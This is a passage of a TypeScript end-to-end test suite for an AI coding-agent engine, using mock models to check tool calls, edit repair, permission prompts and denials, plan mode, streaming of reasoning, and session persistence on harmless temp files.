// v3 Foundation Gate — THE contract for the engine; every scenario must pass. 1-10 are SDK-level
// technical cases (runAgent + a scripted LanguageModelV4 mock): tool calls, edit correctness,
// repair paths, multi-step, cancellation, permissions. 11+ drive the REAL engine through the
// __setEngineModelForTests seam: plan mode, context correctness, streaming/reasoning, session
// persistence, todoWrite, diagnostics feedback, nudges, stream-error surfacing, failover, MCP.
// One file on purpose. Run: npm run test:e2e:foundation

import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';
import type { ToolSet } from 'ai';
import { createMockModel, type MockResponse } from './mockModel';
import { createReadFileTool } from '../src/agent/core/tools/v3/readFile';
import { createEditFileTool } from '../src/agent/core/tools/v3/editFile';
import { runWithWorkspaceRoot } from '../src/agent/core/tools/workspaceRoot';
import { runAgentStream as engineRun, runPlanStream as engineRunPlan, runAskStream as engineRunAsk } from '../src/agent/agent';
import { __setEngineModelForTests } from '../src/agent/core/engine';
import { resolvePolicy, defaultPolicy as prodDefaultPolicy, policyFromSettings, clearSessionGrants } from '../src/permissions/policy';
import { setMcpManager } from '../src/agent/core/tools/mcp/manager';
import { buildV3ToolSet } from '../src/agent/core/tools/v3';
import { createStreamTextSplitter } from '../src/agent/core/routerProvider';
import { composeSystemPrompt } from '../src/context/system';
import { gatherPromptContext, invalidatePromptContext, formatLocalDate } from '../src/context/promptContext';
import * as vscode from 'vscode';
import type { AgentOpts, AgentResult } from '../src/agent/agent';
import type { ChatMessage } from '../src/shared/types';

let failures = 0;
const ok = (name: string, cond: boolean, detail = '') => {
  console.log(`${cond ? 'PASS' : 'FAIL'}  ${name}${detail && !cond ? ` — ${detail}` : ''}`);
  if (!cond) failures++;
};

function makeWorkspace(): { root: string; read: (f: string) => string } {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'tiermux-poc-'));
  fs.writeFileSync(path.join(root, 'foo.txt'), 'hello world', 'utf8');
  fs.writeFileSync(path.join(root, 'bar.txt'), 'second file', 'utf8');
  return { root, read: (f) => fs.readFileSync(path.join(root, f), 'utf8') };
}

/** Collects events so scenarios can assert what actually happened. */
function tracker() {
  const toolEvents: Array<{ toolName: string; status: string; input?: unknown }> = [];
  const chunks: string[] = [];
  const errors: unknown[] = [];
  const approvalRequests: Array<{ tool: string; input?: unknown }> = [];
  return {
    toolEvents, chunks, errors, approvalRequests,
    wire: (t: { onChunk?: (s: string) => void; onTool?: (e: { toolName: string; status: string; input?: unknown }) => void; onError?: (e: unknown) => void }) => ({
      onChunk: (s: string) => { chunks.push(s); t.onChunk?.(s); },
      onTool: (e: { toolName: string; status: string; input?: unknown }) => { toolEvents.push(e); t.onTool?.(e); },
      onError: (e: unknown) => { errors.push(e); t.onError?.(e); },
    }),
  };
}


// ── The REAL engine harness (src/agent/agent.ts → core/engine.ts), used by every scenario ──

/** Minimal AgentOpts for engine turns; scenarios override what they care about. */
function engineOpts(over: Partial<AgentOpts> & { messages: ChatMessage[]; mode: AgentOpts['mode'] }): AgentOpts {
  return {
    effort: 'medium',
    onChunk: () => {},
    onTool: () => {},
    onReasoning: () => {},
    onModel: () => {},
    onFailover: () => {},
    onStep: () => {},
    onTodos: () => {},
    onAskUser: async () => ({ status: 'answered' as const, answers: ['yes'] }),
    onError: () => {},
    ...over,
  };
}

async function engineTurn(model: ReturnType<typeof createMockModel>, opts: AgentOpts): Promise<AgentResult> {
  __setEngineModelForTests(model);
  // The public entries force their mode (same as production callers) — pick by requested mode.
  const entry = opts.mode === 'plan' ? engineRunPlan : opts.mode === 'ask' ? engineRunAsk : engineRun;
  try {
    return await entry(opts);
  } finally {
    __setEngineModelForTests(undefined);
  }
}

/** Engine tool events are `{name, state}` (ToolEvent), not the POC's `{toolName, status}`. */
function engineTracker() {
  const tools: Array<{ name: string; state: string; args?: unknown }> = [];
  const chunks: string[] = [];
  const asks: Array<{ toolName?: string; pattern?: string | string[]; command?: string }> = [];
  return {
    tools, chunks, asks,
    ran: (name: string) => tools.some((e) => e.name === name && e.state === 'done'),
    wire: (verdict: 'once' | 'always' | 'reject' = 'once') => ({
      onTool: (e: unknown) => { tools.push(e as { name: string; state: string; args?: unknown }); },
      onChunk: (t: string) => { chunks.push(t); },
      onPermissionAsk: async (info: { toolName?: string; pattern?: string | string[]; command?: string }) => {
        asks.push(info);
        return verdict;
      },
    }),
  };
}

/** Drives the engine's permission mode, which comes from settings (policyFromSettings), not
 *  from a policy object a caller can hand in — production has no such seam and neither should
 *  the gate. 'always' → ask, 'allowlist' → auto.
 *
 *  'never' is NOT full-auto. It means "disable terminal command execution entirely" — its own
 *  enumDescription — and scenario 29 pins that. For don't-ask runs use `autoApprove: true`. */
function withCommandApproval<T>(value: 'always' | 'allowlist' | 'never', fn: () => Promise<T>): Promise<T> {
  const g = globalThis as { __tiermuxTestConfig?: Record<string, unknown> };
  const prev = g.__tiermuxTestConfig;
  g.__tiermuxTestConfig = { ...(prev ?? {}), commandApproval: value };
  return fn().finally(() => { g.__tiermuxTestConfig = prev; });
}

async function main() {
  // ── Scenario 1: read ─────────────────────────────────────────────────────────
  {
    const ws = makeWorkspace();
    const model = createMockModel([
      { toolCalls: [{ toolName: 'readFile', input: { path: 'foo.txt' } }] },
      { text: 'The file says: hello world' },
    ], 's1');
    const tr = engineTracker();
    const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
      messages: [{ role: 'user', content: 'read foo.txt' }],
      mode: 'agent',
      ...tr.wire(),
    })));
    ok('1. tool executed and succeeded', tr.ran('readFile'), JSON.stringify(tr.tools));
    ok('1. model saw the file content in step 2',
      model.calls.length === 2 && JSON.stringify(model.calls[1].messages).includes('hello world'),
      `call2=${JSON.stringify(model.calls[1]?.messages).slice(0, 200)}`);
    ok('1. read output is line-numbered file format',
      JSON.stringify(model.calls[1].messages).includes('<file path='),
      'real tool contract: cat -n style <file> wrapper');
    ok('1. streamed text arrived', tr.chunks.join('').includes('hello world') || out.text.includes('hello world'),
      `chunks=${JSON.stringify(tr.chunks)} text=${out.text}`);
    ok('1. natural finish', out.finishReason === 'stop', `finishReason=${out.finishReason}`);
    ok('1. two model calls (tool step + synthesis)', model.calls.length === 2, `calls=${model.calls.length}`);
  }

  // ── Scenario 2: edit ─────────────────────────────────────────────────────────
  {
    const ws = makeWorkspace();
    const model = createMockModel([
      { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'goodbye' } }] },
      { text: 'edited' },
    ], 's2');
    await withCommandApproval('never', () => runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
      messages: [{ role: 'user', content: 'change hello to goodbye in foo.txt' }],
      mode: 'agent',
    }))));
    ok('2. edit applied on disk', ws.read('foo.txt') === 'goodbye world', `content=${ws.read('foo.txt')}`);
    ok('2. no repair round was needed', model.calls.length === 2, `calls=${model.calls.length}`);
  }

  // ── Scenario 2b: whitespace-tolerant match + re-indent ───────────────────────
  {
    const ws = makeWorkspace();
    fs.writeFileSync(path.join(ws.root, 'indented.ts'), 'function f() {\n  return 1;\n}\n', 'utf8');
    const model = createMockModel([
      { toolCalls: [{ toolName: 'editFile', input: { path: 'indented.ts', search: 'return 1;', replace: 'return 2;' } }] },
      { text: 'done' },
    ], 's2b');
    await withCommandApproval('never', () => runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
      messages: [{ role: 'user', content: 'return 2 instead' }],
      mode: 'agent',
    }))));
    ok('2b. flexible match + reindent', ws.read('indented.ts') === 'function f() {\n  return 2;\n}\n',
      `content=${JSON.stringify(ws.read('indented.ts'))}`);
  }

  // ── Scenario 3: malformed args → self-correct (repairToolCall) ───────────────
  {
    const ws = makeWorkspace();
    // Call 1 (outer): bad input — path is a number; the real zod union(string, array) rejects it.
    // Call 2 (repair-inner): corrected call. Call 3 (outer step 2): final answer.
    const model = createMockModel([
      { toolCalls: [{ toolName: 'readFile', input: '{"path": 42}' }] },
      { toolCalls: [{ toolName: 'readFile', input: { path: 'foo.txt' } }] },
      { text: 'recovered: the file says hello world' },
    ], 's3');
    const tr = engineTracker();
    const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
      messages: [{ role: 'user', content: 'read foo.txt' }],
      mode: 'agent',
      ...tr.wire(),
    })));
    ok('3. repair consumed exactly one extra model call', model.calls.length === 3, `calls=${model.calls.length}`);
    ok('3. corrected call executed with valid input',
      tr.tools.some((e) => e.name === 'readFile' && e.state === 'done' && (e.args as { path?: string })?.path === 'foo.txt'),
      JSON.stringify(tr.tools));
    ok('3. turn still completed', out.finishReason === 'stop', `finish=${out.finishReason}`);
  }

  // ── Scenario 4: nonexistent tool → self-correct ──────────────────────────────
  {
    const ws = makeWorkspace();
    const model = createMockModel([
      { toolCalls: [{ toolName: 'readTheFile', input: { path: 'foo.txt' } }] },
      { toolCalls: [{ toolName: 'readFile', input: { path: 'foo.txt' } }] },
      { text: 'recovered after name fix' },
    ], 's4');
    const tr = engineTracker();
    const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
      messages: [{ role: 'user', content: 'read foo.txt' }],
      mode: 'agent',
      ...tr.wire(),
    })));
    ok('4. unknown tool repaired to a real one', tr.ran('readFile'), JSON.stringify(tr.tools));
    ok('4. turn completed', out.finishReason === 'stop', `finish=${out.finishReason}`);
  }

  // ── Scenario 5: a tool FAILURE keeps the loop alive and reaches the model ─────
  // Replaces the old "execute() throws → SDK Path B" case, which needed a synthetic throwing
  // stub that exists nowhere in production: every v3 tool catches and returns `{ error }`
  // (readFile.ts's contract note). What production actually depends on is the CONTRACT above
  // that — a failed tool must not end the turn, and its reason must reach the model so the
  // next step can self-correct. That is what is asserted here, on the real toolset.
  {
    const ws = makeWorkspace();
    const model = createMockModel([
      { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'this text is not in the file', replace: 'x' } }] },
      { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'recovered' } }] },
      { text: 'first attempt failed, second worked' },
    ], 's5');
    const tr = engineTracker();
    let crashed = false;
    let out: AgentResult | undefined;
    try {
      out = await withCommandApproval('never', () => runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
        messages: [{ role: 'user', content: 'edit foo.txt' }],
        mode: 'agent',
        ...tr.wire(),
      }))));
    } catch (e) {
      crashed = true;
      console.log('      unexpected throw:', e);
    }
    ok('5. a failing tool did NOT crash the turn', !crashed);
    ok('5. the loop continued to a second attempt', model.calls.length === 3, `calls=${model.calls.length}`);
    ok('5. the failure reason reached the model verbatim',
      JSON.stringify(model.calls[1]?.messages ?? '').includes('Search text not found'),
      `call2=${JSON.stringify(model.calls[1]?.messages).slice(0, 300)}`);
    ok('5. the diagnostic is actionable, not a bare "not found"',
      /no line of it appears|diverges|consecutive block/.test(JSON.stringify(model.calls[1]?.messages ?? '')),
      'editMatch.ts failure diagnostics — see editMatch.e2e.ts');
    ok('5. the recovery edit applied', ws.read('foo.txt') === 'recovered world', `content=${ws.read('foo.txt')}`);
    ok('5. turn completed normally', out?.finishReason === 'stop', `finish=${out?.finishReason}`);
  }

  // ── Scenario 6: 3-5 consecutive tool calls, natural finish ────────────────────
  {
    const ws = makeWorkspace();
    const model = createMockModel([
      { toolCalls: [{ toolName: 'readFile', input: { path: 'foo.txt' } }] },
      { toolCalls: [{ toolName: 'readFile', input: { path: 'bar.txt' } }] },
      { toolCalls: [{ toolName: 'readFile', input: { path: 'foo.txt' } }] },
      { text: 'read all three' },
    ], 's6');
    const tr = engineTracker();
    const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
      messages: [{ role: 'user', content: 'read foo, bar, foo' }],
      mode: 'agent',
      ...tr.wire(),
    })));
    ok('6. four steps ran naturally', model.calls.length === 4, `calls=${model.calls.length}`);
    ok('6. every read executed', tr.tools.filter((e) => e.name === 'readFile' && e.state === 'done').length === 3,
      JSON.stringify(tr.tools));
    ok('6. step cap not hit', out.finishReason === 'stop', `finish=${out.finishReason}`);
  }

  // ── Scenario 7: abort mid-stream ─────────────────────────────────────────────
  {
    const ws = makeWorkspace();
    const model = createMockModel([{ hang: true }], 's7');
    const tr = engineTracker();
    const controller = new AbortController();
    setTimeout(() => controller.abort(), 150);
    let settled = false;
    let rejectReason: unknown = undefined;
    let out: AgentResult | undefined;
    try {
      out = await runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
        messages: [{ role: 'user', content: 'stall forever' }],
        mode: 'agent',
        abortSignal: controller.signal,
        ...tr.wire(),
      })));
      settled = true;
    } catch (e) {
      rejectReason = e;
      settled = true; // rejection with AbortError is an acceptable settle
    }
    const isAbort = rejectReason === undefined || (rejectReason as Error)?.name === 'AbortError';
    ok('7. abort settles the turn', settled && isAbort,
      `reason=${rejectReason ? String((rejectReason as Error).message) : 'resolved'}`);
    ok('7. no tool ran after abort', !tr.tools.some((e) => e.state === 'done'), JSON.stringify(tr.tools));
    ok('7. an abort with nothing streamed stays RESUMABLE (paused, not a blank success)',
      rejectReason !== undefined || out?.paused === true, `paused=${out?.paused} text=${JSON.stringify(out?.text)}`);
  }

  // ── Scenario 8: ask mode → mutating tool prompts ─────────────────────────────
  {
    const ws = makeWorkspace();
    const model = createMockModel([
      { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'asked' } }] },
      { text: 'done after approval' },
    ], 's8');
    const tr = engineTracker();
    const out = await withCommandApproval('always', () => runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
      messages: [{ role: 'user', content: 'edit foo.txt' }],
      mode: 'agent',
      sessionId: 's8',
      ...tr.wire('once'),
    }))));
    ok('8. user was asked once', tr.asks.length === 1 && tr.asks[0].toolName === 'editFile',
      JSON.stringify(tr.asks));
    ok('8. the ask carried the real path, not a bare tool name', tr.asks[0]?.pattern === 'foo.txt', JSON.stringify(tr.asks));
    ok('8. approved edit applied', ws.read('foo.txt') === 'asked world', `content=${ws.read('foo.txt')}`);
    ok('8. turn completed', out.finishReason === 'stop', `finish=${out.finishReason}`);
  }

  // ── Scenario 8b: a REJECTED approval blocks the write and the turn survives ──
  {
    const ws = makeWorkspace();
    const model = createMockModel([
      { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'nope' } }] },
      { text: 'the user declined' },
    ], 's8b');
    const tr = engineTracker();
    const out = await withCommandApproval('always', () => runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
      messages: [{ role: 'user', content: 'edit foo.txt' }],
      mode: 'agent',
      sessionId: 's8b',
      ...tr.wire('reject'),
    }))));
    ok('8b. rejection leaves the file untouched', ws.read('foo.txt') === 'hello world', `content=${ws.read('foo.txt')}`);
    ok('8b. the turn still completed instead of erroring out', out.finishReason === 'stop', `finish=${out.finishReason}`);
  }

  // ── Scenario 9: auto mode → read auto, mutating prompts ───────────────────────
  {
    const ws = makeWorkspace();
    const model = createMockModel([
      { toolCalls: [{ toolName: 'readFile', input: { path: 'foo.txt' } }] },
      { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'auto' } }] },
      { text: 'done' },
    ], 's9');
    const tr = engineTracker();
    await withCommandApproval('allowlist', () => runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
      messages: [{ role: 'user', content: 'read then edit' }],
      mode: 'agent',
      sessionId: 's9',
      ...tr.wire('once'),
    }))));
    ok('9. read-only ran without asking', tr.asks.length === 1 && tr.asks[0].toolName === 'editFile',
      JSON.stringify(tr.asks));
    ok('9. mutating edit applied after ask', ws.read('foo.txt') === 'auto world', `content=${ws.read('foo.txt')}`);
  }

  // ── Scenario 9b: a DENIED call is terminal on the card and intact in the transcript ──────────
  // QA 2026-11-25: the unexecuted-calls fallback mislabeled a policy denial as "the connection
  // dropped" and dropped the call from the transcript while KEEPING its denial result — an orphaned
  // tool result that a Continue would send to providers. A denial is neither: the card says why,
  // and the call stays paired with its result. ('reject' on the approval card is what denies.)
  {
    const ws = makeWorkspace();
    const model = createMockModel([
      { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'nope' } }] },
      { text: 'could not edit' },
    ], 's9b');
    const tr = engineTracker();
    const out = await withCommandApproval('always', () => runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
      messages: [{ role: 'user', content: 'edit foo.txt' }],
      mode: 'agent',
      sessionId: 's9b',
      ...tr.wire('reject'),
    }))));
    ok('9b. the approval was asked and rejected', tr.asks.length === 1 && tr.asks[0].toolName === 'editFile', JSON.stringify(tr.asks));
    ok('9b. the file was NOT edited', ws.read('foo.txt') === 'hello world', `content=${ws.read('foo.txt')}`);
    // Review finding 4: a denied call is not a change — no changed-file entry, so no work report
    // and no verify pass for work that never happened.
    ok('9b. the denied edit is not reported as a changed file', !(out.changedFiles ?? []).some((f) => f.path === 'foo.txt') && !out.workReport,
      JSON.stringify({ changed: out.changedFiles, report: out.workReport }));
    const editEvents = tr.tools.filter((e) => e.name === 'editFile');
    ok('9b. the denied call ends as an error on the card, never left running',
      editEvents.some((e) => e.state === 'error') && !editEvents.some((e, i) => e.state === 'running' && !editEvents.slice(i + 1).some((x) => x.toolCallId === e.toolCallId && (x.state === 'error' || x.state === 'done'))),
      JSON.stringify(editEvents.map((e) => e.state)));
    ok('9b. the card says DENIED, not a dropped connection',
      JSON.stringify(editEvents).includes('Denied') && !JSON.stringify(editEvents).includes('connection to the model dropped'),
      JSON.stringify(editEvents.map((e) => e.detail)));
    const w = model.calls.at(-1)?.messages ?? [];
    ok('9b. the model is told the call was denied', JSON.stringify(w).includes('denied'), JSON.stringify(w).slice(-260));
    // The corruption the fallback used to produce: the call dropped from the transcript while its
    // denial result stayed — a tool result no assistant message answers, which providers reject.
    const saved = JSON.stringify(out.workMessages ?? []);
    const orphan = (out.workMessages ?? []).some((m) => m.role === 'tool'
      && !(out.workMessages ?? []).some((a) => a.role === 'assistant' && (a.tool_calls ?? []).some((c) => c.id === m.tool_call_id)));
    ok('9b. the saved transcript keeps the call paired with its denial (no orphaned tool result)',
      !orphan && saved.includes('tool_call_id') && saved.includes('denied'),
      `orphan=${orphan} saved=${saved.slice(0, 300)}`);
  }

  // ── Scenario 10: full-auto, alwaysDeny wins ──────────────────────────────────
  {
    const ws = makeWorkspace();
    clearSessionGrants('s10');
    // A session deny grant, set the way production sets one: policyFromSettings hands back the
    // STORED set reference, so adding here is what a "deny always" click does.
    policyFromSettings(false, 'agent', 's10').alwaysDeny.add('editFile');
    const model = createMockModel([
      { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'DENIED' } }] },
      { toolCalls: [{ toolName: 'writeFile', input: { path: 'new.txt', content: 'written in full-auto' } }] },
      { text: 'done' },
    ], 's10');
    const tr = engineTracker();
    const out = await withCommandApproval('never', () => runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
      messages: [{ role: 'user', content: 'edit then write' }],
      mode: 'agent',
      sessionId: 's10',
      ...tr.wire('once'),
    }))));
    ok('10. alwaysDeny blocked the edit', ws.read('foo.txt') === 'hello world', `content=${ws.read('foo.txt')}`);
    ok('10. no approval asked in full-auto', tr.asks.length === 0, JSON.stringify(tr.asks));
    ok('10. non-denied tool auto-ran', ws.read('new.txt') === 'written in full-auto');
    ok('10. turn completed', out.finishReason === 'stop', `finish=${out.finishReason}`);
    clearSessionGrants('s10');
  }

  // ── Scenarios 11-14: the REAL engine, same helpers as 1-10 (hoisted to module scope) ──

  // ── Scenario 11: Plan mode flow (§12) ────────────────────────────────────────
  {
    const ws = makeWorkspace();
    const planModel = createMockModel([
      { toolCalls: [{ toolName: 'readFile', input: { path: 'foo.txt' } }] },
      // The plan arrives as an exitPlanMode TOOL CALL, not markdown the host has to recognize
      // (2026-08-31 redesign — see scripts/exitPlanMode.e2e.ts for the boundary's own suite).
      { toolCalls: [{ toolName: 'exitPlanMode', input: {
        outcome: 'plan',
        title: 'Rename greeting',
        interpretation: 'the greeting text in foo.txt should read "goodbye" instead of "hello"',
        steps: [{ what: 'Replace "hello" with "goodbye"', files: ['foo.txt'], evidence: 'foo.txt:1 still reads "hello"', verify: 'read foo.txt again' }],
      } }] },
    ], 's11-plan');

    const planTr = tracker();
    const planResult = await runWithWorkspaceRoot(ws.root, () => engineTurn(planModel, engineOpts({
      messages: [{ role: 'user', content: 'plan renaming hello to goodbye in foo.txt' }],
      mode: 'plan',
      ...planTr.wire({}),
    })));

    ok('11. plan toolset offers read+shell+exitPlanMode, NOT editors',
      planModel.calls[0].tools.includes('runCommand') && planModel.calls[0].tools.includes('readFile')
      && planModel.calls[0].tools.includes('exitPlanMode') && !planModel.calls[0].tools.includes('editFile'),
      `tools=${JSON.stringify(planModel.calls[0].tools)}`);
    ok('11. read executed during planning', planTr.toolEvents.some((e: { name?: string; state?: string }) => e.name === 'readFile' && e.state === 'done'));
    ok('11. the plan reaches the host as validated structure, not prose to classify',
      planResult.plan?.title === 'Rename greeting' && planResult.plan?.steps[0]?.files?.[0] === 'foo.txt',
      `plan=${JSON.stringify(planResult.plan)}`);
    ok('11. exitPlanMode ends the planning turn', planModel.calls.length === 2, `calls=${planModel.calls.length}`);

    // §12 policy profile, asserted directly: read free, shell ASKS, edit hard-denied even
    // with alwaysAllow set (approve ≠ blanket approval).
    const planPolicy = { ...prodDefaultPolicy, sessionMode: 'plan' as const, alwaysAllow: new Set(['editFile']) };
    const readVerdict = await resolvePolicy({ toolName: 'readFile' }, planPolicy);
    const shellVerdict = await resolvePolicy({ toolName: 'runCommand' }, planPolicy, async () => { throw new Error('must ask'); }).catch(() => 'ASKED');
    const editVerdict = await resolvePolicy({ toolName: 'editFile' }, planPolicy);
    ok('11. policy: read auto-approved in plan mode', readVerdict === 'approved' || (readVerdict as { type: string }).type === 'approved');
    ok('11. policy: shell ASKS in plan mode', shellVerdict === 'ASKED', String(shellVerdict));
    ok('11. policy: edit hard-denied even with alwaysAllow', (editVerdict as { type: string }).type === 'denied');

    // Approve flow: setMode('agent') + history kept → every tool re-gated (no blanket).
    const agentTr = tracker();
    const approvals: string[] = [];
    const agentModel = createMockModel([
      { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'goodbye' } }] },
      { text: 'executed the plan' },
    ], 's11-agent');
    await runWithWorkspaceRoot(ws.root, () => engineTurn(agentModel, engineOpts({
      messages: [...(planResult.workMessages ?? []), { role: 'user', content: 'Approved. Execute the plan.' }],
      mode: 'agent',
      ...agentTr.wire({}),
      onPermissionAsk: async () => { approvals.push('editFile'); return 'once'; },
    })));
    ok('11. approve → agent mode, edit re-gated through ask', approvals.length === 1 && approvals[0] === 'editFile',
      `approvals=${JSON.stringify(approvals)}`);
    ok('11. approved edit applied', ws.read('foo.txt') === 'goodbye world', `content=${ws.read('foo.txt')}`);
  }

  // ── Scenario 12: Context correctness (engine-owned slice) ───────────────────
  {
    const ws = makeWorkspace();
    const m1 = createMockModel([
      { toolCalls: [{ toolName: 'readFile', input: { path: 'foo.txt' } }] },
      { text: 'it says hello world' },
    ], 's12a');
    const r1 = await runWithWorkspaceRoot(ws.root, () => engineTurn(m1, engineOpts({
      messages: [{ role: 'user', content: 'read foo.txt and remember it' }],
      mode: 'agent',
    })));

    const m2 = createMockModel([{ text: 'hello world, as I read earlier' }], 's12b');
    await runWithWorkspaceRoot(ws.root, () => engineTurn(m2, engineOpts({
      messages: [...(r1.workMessages ?? []), { role: 'user', content: 'what did foo.txt say? quote it exactly' }],
      mode: 'ask',
    })));

    const prompt2 = JSON.stringify(m2.calls[0].messages);
    ok('12. prior tool result reaches the next turn verbatim', prompt2.includes('hello world'));
    ok('12. user text reaches the model verbatim', prompt2.includes('quote it exactly'));
    ok('12. nothing fabricated — unmentioned file absent from context', !prompt2.includes('bar.txt'), 'bar.txt was never referenced');
  }

  // ── Scenario 13: Streaming + reasoning + think-tag ───────────────────────────
  {
    const ws = makeWorkspace();
    const events: string[] = [];
    const chunks: string[] = [];
    const m = createMockModel([
      { reasoning: 'locating the file first', toolCalls: [{ toolName: 'readFile', input: { path: 'foo.txt' } }] },
      { reasoning: 'now answering', text: 'The file says hello world' },
    ], 's13');
    const r = await runWithWorkspaceRoot(ws.root, () => engineTurn(m, engineOpts({
      messages: [{ role: 'user', content: 'read foo.txt' }],
      mode: 'agent',
      onChunk: (t) => { chunks.push(t); events.push(`text:${t}`); },
      onReasoning: (t) => { events.push(`reasoning:${t}`); },
      onTool: (e) => { events.push(`tool:${(e as { name: string }).name}:${(e as { state: string }).state}`); },
    })));
    ok('13. reasoning reached the reasoning channel', (r.reasoning ?? '').includes('locating the file first') && (r.reasoning ?? '').includes('now answering'),
      `reasoning=${JSON.stringify(r.reasoning)}`);
    ok('13. reasoning never leaked into chat text', !r.text.includes('locating the file first') && !chunks.join('').includes('locating'),
      `text=${r.text} chunks=${JSON.stringify(chunks)}`);
    ok('13. reasoning precedes text within a step', events.indexOf('reasoning:now answering') < events.findIndex((e) => e.startsWith('text:')),
      `events=${JSON.stringify(events)}`);
    ok('13. tool events fired', events.some((e) => e.startsWith('tool:readFile:')));

    // Think-tag no-leak through the STREAMING path's own splitter (full matrix in
    // thinkSplit.e2e.ts — this is the in-gate spot check, incl. the R1 regression shape).
    const splitter = createStreamTextSplitter();
    let leaked = '';
    let reasoning = '';
    for (const chunk of ['<thi', 'nk>secret reasoning</th', 'ink>visible answer']) {
      const out = splitter.feed(chunk, '');
      leaked += out.text;
      reasoning += out.reasoning;
    }
    const f = splitter.flush();
    leaked += f.text; reasoning += f.reasoning;
    ok('13. split <think> tags: zero leak, reasoning captured',
      leaked === 'visible answer' && reasoning === 'secret reasoning',
      `text=${JSON.stringify(leaked)} reasoning=${JSON.stringify(reasoning)}`);
    const dup = createStreamTextSplitter();
    const d1 = dup.feed('<think>same words</think>', 'same words');
    ok('13. duplicate reasoning suppressed (first channel wins)', d1.reasoning === 'same words', `reasoning=${JSON.stringify(d1.reasoning)}`);
  }

  // ── Scenario 14: Session persistence (transcript round-trip) ─────────────────
  {
    const ws = makeWorkspace();
    const m1 = createMockModel([
      { toolCalls: [{ toolName: 'readFile', input: { path: 'foo.txt' } }] },
      { text: 'read it, the greeting is hello world' },
    ], 's14a');
    const r1 = await runWithWorkspaceRoot(ws.root, () => engineTurn(m1, engineOpts({
      messages: [{ role: 'user', content: 'read foo.txt' }],
      mode: 'agent',
    })));

    // Simulated close/reopen: a FRESH engine turn seeded with the persisted transcript.
    // The model must already SEE foo.txt's content — no re-read, no re-plan.
    const tr2 = tracker();
    const m2 = createMockModel([
      { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'goodbye' } }] },
      { text: 'edited as planned' },
    ], 's14b');
    await runWithWorkspaceRoot(ws.root, () => engineTurn(m2, engineOpts({
      messages: [...(r1.workMessages ?? []), { role: 'user', content: 'now change hello to goodbye in foo.txt' }],
      mode: 'agent',
      ...tr2.wire({}),
      onPermissionAsk: async () => 'once',
    })));

    const prompt2 = JSON.stringify(m2.calls[0].messages);
    ok('14. reopened turn sees prior tool results', prompt2.includes('hello world'));
    ok('14. no re-read — readFile NOT called in turn 2', !tr2.toolEvents.some((e: { name?: string }) => e.name === 'readFile'),
      `events=${JSON.stringify(tr2.toolEvents.map((e: { name?: string }) => e.name))}`);
    ok('14. agent-mode toolset recovered (editFile offered)', m2.calls[0].tools.includes('editFile'));
    ok('14. edit applied from recovered context', ws.read('foo.txt') === 'goodbye world', `content=${ws.read('foo.txt')}`);
  }

  // ── Scenario 15: todoWrite tool end-to-end ──────────────────────────────────
  {
    const ws = makeWorkspace();
    const seenTodos: Array<Array<{ content: string; status: string }>> = [];
    const m = createMockModel([
      { toolCalls: [{ toolName: 'todoWrite', input: { todos: [
        { content: 'Fix the loop', status: 'in_progress' },
        { content: 'Add a test', status: 'pending' },
        { content: 'Update docs', status: 'pending' },
      ] } }] },
      { text: 'all done' },
    ], 's15');
    const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(m, engineOpts({
      messages: [{ role: 'user', content: 'do the three things' }],
      mode: 'agent',
      onTodos: (todos) => { seenTodos.push(todos as never); },
    })));
    ok('15. onTodos fired once with parsed items', seenTodos.length === 1 && seenTodos[0].length === 3 && seenTodos[0][0].content === 'Fix the loop' && seenTodos[0][0].status === 'in_progress',
      `seen=${JSON.stringify(seenTodos)}`);
    const prompt2 = JSON.stringify(m.calls[1]?.messages ?? []);
    ok('15. confirmation reached step-2 messages', prompt2.includes('Task list updated') && prompt2.includes('Fix the loop'));
    ok('15. turn completed', out.finishReason === 'stop', `finish=${out.finishReason}`);

    const { buildV3ToolSet } = await import('../src/agent/core/tools/v3');
    ok('15. todoWrite offered in all 3 modes', ['agent', 'plan', 'ask'].every((mode) => 'todoWrite' in buildV3ToolSet(mode as never)));
  }

  // ── Scenario 16: project rules reach the system prompt ──────────────────────
  {
    const ws = makeWorkspace();
    fs.writeFileSync(path.join(ws.root, 'AGENTS.md'), 'ALWAYS use tabs. Never touch src/legacy/.', 'utf8');
    const prevFolders = vscode.workspace.workspaceFolders;
    (vscode.workspace as unknown as { workspaceFolders: unknown }).workspaceFolders = [
      { uri: vscode.Uri.file(ws.root), name: path.basename(ws.root), index: 0 },
    ];
    invalidatePromptContext();
    try {
      const m = createMockModel([{ text: 'noted the rules' }], 's16');
      await runWithWorkspaceRoot(ws.root, () => engineTurn(m, engineOpts({
        messages: [{ role: 'user', content: 'hello' }],
        mode: 'agent',
      })));
      const system = JSON.stringify(m.calls[0].messages);
      ok('16. AGENTS.md body reached the model', system.includes('ALWAYS use tabs'), system.slice(0, 200));
      ok('16. rules wrapped in <project_rules>', system.includes('<project_rules>'));

